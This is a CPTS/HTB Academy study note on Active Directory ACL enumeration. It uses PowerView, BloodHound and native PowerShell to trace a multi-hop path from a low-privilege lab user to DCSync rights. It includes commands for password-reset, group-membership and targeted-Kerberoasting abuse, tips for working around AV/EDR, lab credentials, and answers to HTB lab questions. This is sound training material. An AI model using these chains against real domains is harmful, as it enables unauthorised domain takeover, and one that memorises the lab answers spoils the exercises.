---
tags:
  - cpts
  - active-directory
  - acl-enumeration
  - powerview
  - bloodhound
  - privilege-escalation
date: "2026-08-14"
status: complete
difficulty: high
---

# 🔍 ACL Enumeration & Abuse Paths

> [!ABSTRACT] Objective
> Systematically enumerate and analyze Access Control Lists (ACLs) in Active Directory to discover complex, multi-hop privilege escalation paths from low-privilege users to domain administrative access using PowerView and BloodHound.

> [!INFO] Strategic Context & ACL Fundamentals
> - **Access Control Entries (ACEs):** Individual permission entries within ACLs.
> - **Security Identifiers (SIDs):** Unique identifiers for security principals.
> - **Extended Rights:** Special permissions beyond standard read/write operations (e.g., Force Password Reset).
> - **Object Types:** Users, groups, computers, and domain objects with ACLs.
> - **Attack Chains:** Multi-hop privilege escalation through ACL exploitation.

> [!ATTENTION] Common ACL Attack Scenarios
> - **Targeted Enumeration:** Starting from controlled user accounts.
> - **Group Membership Manipulation:** Adding users to privileged groups (`GenericWrite` / `Self-Membership`).
> - **Password Reset Rights:** Force changing other users' passwords (`User-Force-Change-Password`).
> - **GenericAll/GenericWrite:** Comprehensive control over target objects.
> - **DCSync Rights:** Domain replication permissions for credential extraction (`DS-Replication-Get-Changes`).

---

## 🔧 PowerView ACL Enumeration

### 📊 Basic ACL Discovery

> [!EXAMPLE] The "Noisy" Approach: Find-InterestingDomainAcl
> ```powershell
> # Import PowerView module
> Import-Module .\PowerView.ps1
> 
> # Find interesting ACLs (WARNING: Massive output!)
> Find-InterestingDomainAcl
> ```

> [!QUOTE] Example Output (Truncated)
> ```powershell
> ObjectDN                : DC=INLANEFREIGHT,DC=LOCAL
> AceQualifier            : AccessAllowed
> ActiveDirectoryRights   : ExtendedRight
> ObjectAceType           : ab721a53-1e2f-11d0-9819-00aa0040529b
> SecurityIdentifier      : S-1-5-21-3842939050-3880317879-2865463114-5189
> IdentityReferenceName   : Exchange Windows Permissions
> ```

> [!WARNING] Problem with Basic Enumeration
> - **Information Overload:** Returns massive amounts of data (hundreds/thousands of entries).
> - **Time Consumption:** Extremely inefficient during time-boxed assessments.
> - **Analysis Paralysis:** Difficult to identify actionable attack paths.
> - **Context Missing:** Lacks focus on *your* controlled users/assets.

---

## 🎯 Targeted ACL Enumeration Strategy (The Right Way)

> [!ATTENTION] Step 1: Convert Username to SID
> Always convert your compromised user to a SID first for precise filtering.
> ```powershell
> # Convert target username to Security Identifier
> $sid = Convert-NameToSid wley
> 
> # Verify SID conversion
> Write-Host "User SID: $sid"
> ```

> [!EXAMPLE] Step 2: Basic Object ACL Search (Without GUID Resolution)
> ```powershell
> # Search for objects where our user has rights (RAW GUID format)
> Get-DomainObjectACL -Identity * | ? {$_.SecurityIdentifier -eq $sid}
> ```

> [!QUOTE] Example Raw Output (Notice the useless GUIDs)
> ```powershell
> ObjectDN               : CN=Dana Amundsen,OU=DevOps,OU=IT...
> ObjectSID              : S-1-5-21-3842939050-3880317879-2865463114-1176
> ActiveDirectoryRights  : ExtendedRight
> ObjectAceType          : 00299570-246d-11d0-a768-00aa006e0529  # ← Raw GUID (not human-readable)
> SecurityIdentifier     : S-1-5-21-3842939050-3880317879-2865463114-1181
> AceType                : AccessAllowedObject
> ```

> [!EXAMPLE] Step 3: Manual GUID to Rights Mapping (If needed)
> ```powershell
> # Method 1: Manual GUID lookup
> $guid = "00299570-246d-11d0-a768-00aa006e0529"
> Get-ADObject -SearchBase "CN=Extended-Rights,$((Get-ADRootDSE).ConfigurationNamingContext)" -Filter {ObjectClass -like 'ControlAccessRight'} -Properties * | Select Name,DisplayName,DistinguishedName,rightsGuid | ? {$_.rightsGuid -eq $guid} | fl
> ```

> [!QUOTE] GUID Resolution Output
> ```powershell
> Name              : User-Force-Change-Password
> DisplayName       : Reset Password
> rightsGuid        : 00299570-246d-11d0-a768-00aa006e0529
> ```

> [!ATTENTION] Step 4: Automated GUID Resolution with `-ResolveGUIDs` (RECOMMENDED)
> **Always use this flag.** It saves hours of manual GUID mapping during an exam.
> ```powershell
> # Search with automatic GUID-to-name resolution
> Get-DomainObjectACL -ResolveGUIDs -Identity * | ? {$_.SecurityIdentifier -eq $sid}
> ```

> [!QUOTE] Human-Readable Output
> ```powershell
> ObjectDN               : CN=Dana Amundsen,OU=DevOps,OU=IT...
> ActiveDirectoryRights  : ExtendedRight
> ObjectAceType          : User-Force-Change-Password  # ← Human-readable!
> SecurityIdentifier     : S-1-5-21-3842939050-3880317879-2865463114-1181
> AceType                : AccessAllowedObject
> ```

---

## 🔄 Alternative Native PowerShell Methods

> [!EXAMPLE] Native Method: Using Get-Acl and Get-ADUser
> Use this if PowerView is blocked by AV/EDR.
> ```powershell
> # Step 1: Create list of all domain users
> Get-ADUser -Filter * | Select-Object -ExpandProperty SamAccountName > ad_users.txt
> 
> # Step 2: Foreach loop to check ACLs for each user
> foreach($line in [System.IO.File]::ReadLines("C:\Users\htb-student\Desktop\ad_users.txt")) {
>     get-acl "AD:\$(Get-ADUser $line)" | Select-Object Path -ExpandProperty Access | Where-Object {$_.IdentityReference -match 'INLANEFREIGHT\\wley'}
> }
> ```

> [!CAUTION] Performance Note for Native Methods
> - **Much Slower:** Takes significantly longer than PowerView.
> - **Resource Intensive:** High CPU/memory usage in large environments.
> - **Less Efficient:** Requires additional manual GUID resolution steps.

---

## 🔗 Multi-Hop Attack Path Discovery

> [!ATTENTION] The Attack Chain Mental Model
> ```text
> wley → [User-Force-Change-Password] → damundsen 
>      → [GenericWrite] → Help Desk Level 1 
>      → [MemberOf/Nested] → Information Technology 
>      → [GenericAll] → adunn 
>      → [DCSync Rights] → DOMAIN COMPROMISE
> ```

> [!EXAMPLE] Step 1: Initial User (wley) Analysis
> ```powershell
> $sid = Convert-NameToSid wley
> Get-DomainObjectACL -ResolveGUIDs -Identity * | ? {$_.SecurityIdentifier -eq $sid}
> # Result: wley has User-Force-Change-Password over damundsen
> ```

> [!EXAMPLE] Step 2: Second Hop Analysis (damundsen)
> ```powershell
> $sid2 = Convert-NameToSid damundsen
> Get-DomainObjectACL -ResolveGUIDs -Identity * | ? {$_.SecurityIdentifier -eq $sid2} -Verbose
> ```
> **💡 Key Finding:** `damundsen` has **GenericWrite** over "Help Desk Level 1" group!

> [!EXAMPLE] Step 3: Group Nesting Analysis
> ```powershell
> # Check if Help Desk Level 1 is nested in other groups
> Get-DomainGroup -Identity "Help Desk Level 1" | select memberof
> ```
> **💡 Discovery:** Help Desk Level 1 is nested in **"Information Technology"** group!

> [!EXAMPLE] Step 4: Information Technology Group Rights
> ```powershell
> $itgroupsid = Convert-NameToSid "Information Technology"
> Get-DomainObjectACL -ResolveGUIDs -Identity * | ? {$_.SecurityIdentifier -eq $itgroupsid} -Verbose
> ```
> **💡 Key Finding:** Information Technology group has **GenericAll** over `adunn` user!

> [!EXAMPLE] Step 5: Final Target Analysis (adunn)
> ```powershell
> $adunnsid = Convert-NameToSid adunn
> Get-DomainObjectACL -ResolveGUIDs -Identity * | ? {$_.SecurityIdentifier -eq $adunnsid} -Verbose
> ```
> **💡 JACKPOT:** `adunn` has **DS-Replication-Get-Changes** and **DS-Replication-Get-Changes-In-Filtered-Set** → **DCSync Attack!**

---

## 🩸 BloodHound ACL Visualization

> [!EXAMPLE] Data Collection
> ```bash
> # Collect data with SharpHound (Windows)
> .\SharpHound.exe -c All --zipfilename ILFREIGHT
> 
> # Or from Linux (BloodHound.py)
> bloodhound-python -u forend -p Klmcargo2 -ns 172.16.5.5 -d inlanefreight.local -c all
> ```

> [!CHECK] Visual Analysis Workflow
> 1. **Set Starting Node:** Search for and select `wley@INLANEFREIGHT.LOCAL`.
> 2. **Node Info Tab:** Scroll to "Outbound Control Rights".
> 3. **First Degree Object Control:** Shows direct rights (ForceChangePassword → damundsen).
> 4. **Transitive Object Control:** Shows full attack path (16 total objects).

> [!EXAMPLE] Essential BloodHound Cypher Queries
> ```cypher
> // Find shortest paths from a specific user to all other users
> MATCH (u:User {name:"WLEY@INLANEFREIGHT.LOCAL"}), (t:User), p=shortestPath((u)-[*1..]->(t)) WHERE u <> t RETURN p
> 
> // Find DCSync-capable users
> MATCH (u:User)-[:MemberOf*1..]->(:Group)-[:GetChanges|GetChangesAll]->(:Domain) RETURN u.name
> ```

> [!INFO] BloodHound Interface Features
> - **Right-Click Help Menus:** Provides specific tool commands and OPSEC considerations for each edge.
> - **Pre-Built Queries:** "Find Shortest Paths to Domain Admins", "Find Principals with DCSync Rights".

---

## 🎯 HTB Academy Lab Solutions

> [!SUCCESS] Question 1: Rights GUID for User-Force-Change-Password
> **Question:** "What is the rights GUID for User-Force-Change-Password?"
> ```powershell
> Get-ADObject -SearchBase "CN=Extended-Rights,$((Get-ADRootDSE).ConfigurationNamingContext)" -Filter {Name -like 'User-Force-Change-Password'} -Properties * | Select rightsGuid
> ```
> **✅ Answer:** `00299570-246d-11d0-a768-00aa006e0529`

> [!SUCCESS] Question 2: PowerView Human-Readable Flag
> **Question:** "What flag can we use with PowerView to show us the ObjectAceType in a human-readable format during our enumeration?"
> **✅ Answer:** `-ResolveGUIDs`

> [!SUCCESS] Question 3: damundsen Privileges
> **Question:** "What privileges does the user damundsen have over the Help Desk Level 1 group?"
> ```powershell
> $sid2 = Convert-NameToSid damundsen
> Get-DomainObjectACL -ResolveGUIDs -Identity * | ? {$_.SecurityIdentifier -eq $sid2} -Verbose
> # Look for Help Desk Level 1 -> ActiveDirectoryRights : ListChildren, ReadProperty, GenericWrite
> ```
> **✅ Answer:** `GenericWrite`

> [!SUCCESS] Question 4: forend Rights over dpayne
> **Question:** "Using the skills learned in this section, enumerate the ActiveDirectoryRights that the user forend has over the user dpayne (Dagmar Payne)."
> ```powershell
> # RDP: xfreerdp /v:10.129.149.107 /u:htb-student /p:Academy_student_AD!
> cd C:\Tools\
> Import-Module .\PowerView.ps1
> $sid = Convert-NameToSid forend
> Get-DomainObjectACL -Identity * | ? {$_.SecurityIdentifier -eq $sid}
> ```
> **✅ Answer:** `GenericAll`

> [!SUCCESS] Question 5: forend ObjectAceType over GPO Management
> **Question:** "What is the ObjectAceType of the first right that the forend user has over the GPO Management group? (two words in the format Word-Word)"
> ```powershell
> Get-DomainObjectAcl -ResolveGUIDs -Identity "GPO Management" | ? {$_.SecurityIdentifier -eq $sid}
> # Look at the first entry -> ObjectAceType : Self-Membership
> ```
> **✅ Answer:** `Self-Membership`

---

## 🔧 Advanced ACL Enumeration & Attack Patterns

> [!EXAMPLE] Targeted Rights Enumeration (Hunting for specific abuses)
> ```powershell
> # Find users with Force-Change-Password rights
> Get-DomainObjectACL -ResolveGUIDs -Identity * | ? {$_.ObjectAceType -eq "User-Force-Change-Password"}
> 
> # Find GenericAll rights (Full Control)
> Get-DomainObjectACL -ResolveGUIDs -Identity * | ? {$_.ActiveDirectoryRights -match "GenericAll"}
> 
> # Find Group Membership manipulation rights
> Get-DomainObjectACL -ResolveGUIDs -Identity * | ? {$_.ObjectAceType -match "Self-Membership"}
> 
> # Find DCSync-capable accounts
> Get-DomainObjectACL -ResolveGUIDs -Identity * | ? {$_.ObjectAceType -match "DS-Replication-Get-Changes"}
> ```

> [!EXAMPLE] Executing the Attacks (PowerView)
> ```powershell
> # 1. Password Reset Attack (User-Force-Change-Password)
> $UserPassword = ConvertTo-SecureString 'Password123!' -AsPlainText -Force
> Set-DomainUserPassword -Identity damundsen -AccountPassword $UserPassword
> 
> # 2. Group Membership Manipulation (Self-Membership / GenericWrite)
> Add-DomainGroupMember -Identity "Help Desk Level 1" -Members damundsen
> 
> # 3. Targeted Kerberoasting (GenericAll / GenericWrite)
> Set-DomainObject -Credential $Cred2 -Identity adunn -SET @{serviceprincipalname='notahacker/LEGIT'} -Verbose
> ```

---

## ⚡ Quick Reference & Workflows

> [!CHECK] Common ACL Rights & Attack Vectors
> | **Right Type** | **Capability** | **Attack Vector** |
> |---|---|---|
> | **User-Force-Change-Password** | Reset user passwords | Password reset attack (`Set-DomainUserPassword`) |
> | **GenericAll** | Full control over object | Complete compromise (Password reset, SPN add, Group add) |
> | **GenericWrite** | Modify object properties | Group membership, attributes, Targeted Kerberoasting |
> | **Self-Membership** | Add self to group | Privilege escalation (`Add-DomainGroupMember`) |
> | **DS-Replication-Get-Changes** | Domain replication | DCSync attack (Requires both Get-Changes and Get-Changes-All) |
> | **WriteProperty** | Modify specific properties | Targeted attribute changes |

> [!CHECK] Essential ACL Enumeration Workflow
> 1. **Import PowerView:** `Import-Module .\PowerView.ps1`
> 2. **Convert to SID:** `$sid = Convert-NameToSid [USERNAME]`
> 3. **Find Rights:** `Get-DomainObjectACL -ResolveGUIDs -Identity * | ? {$_.SecurityIdentifier -eq $sid}`
> 4. **Analyze Target:** `Get-DomainObjectACL -ResolveGUIDs -Identity [TARGET_OBJECT]`
> 5. **Check Nesting:** `Get-DomainGroup -Identity [GROUP_NAME] | select memberof`
> 6. **Repeat:** Recursively enumerate each newly compromised target.

---

## 🧠 Key Takeaways

> [!TLDR] ACL Enumeration Best Practices
> - **Start Targeted:** Begin with controlled users (`Convert-NameToSid`), not domain-wide sweeps (`Find-InterestingDomainAcl`), to avoid analysis paralysis.
> - **Always use `-ResolveGUIDs`:** Raw GUIDs are useless in a time-crunch. Always prefer human-readable output.
> - **Think Multi-Hop:** Each user compromise opens new attack vectors. Map the chain: User → Group → User → Domain.
> - **Group Nesting is Critical:** Don't forget to check `memberof` to find transitive privilege inheritance.
> - **Tool Redundancy:** Have native PowerShell (`Get-Acl`) alternatives ready when PowerView is flagged by AV/EDR.
> - **BloodHound Confirmation:** Always use BloodHound to visually validate the complex manual paths you discover.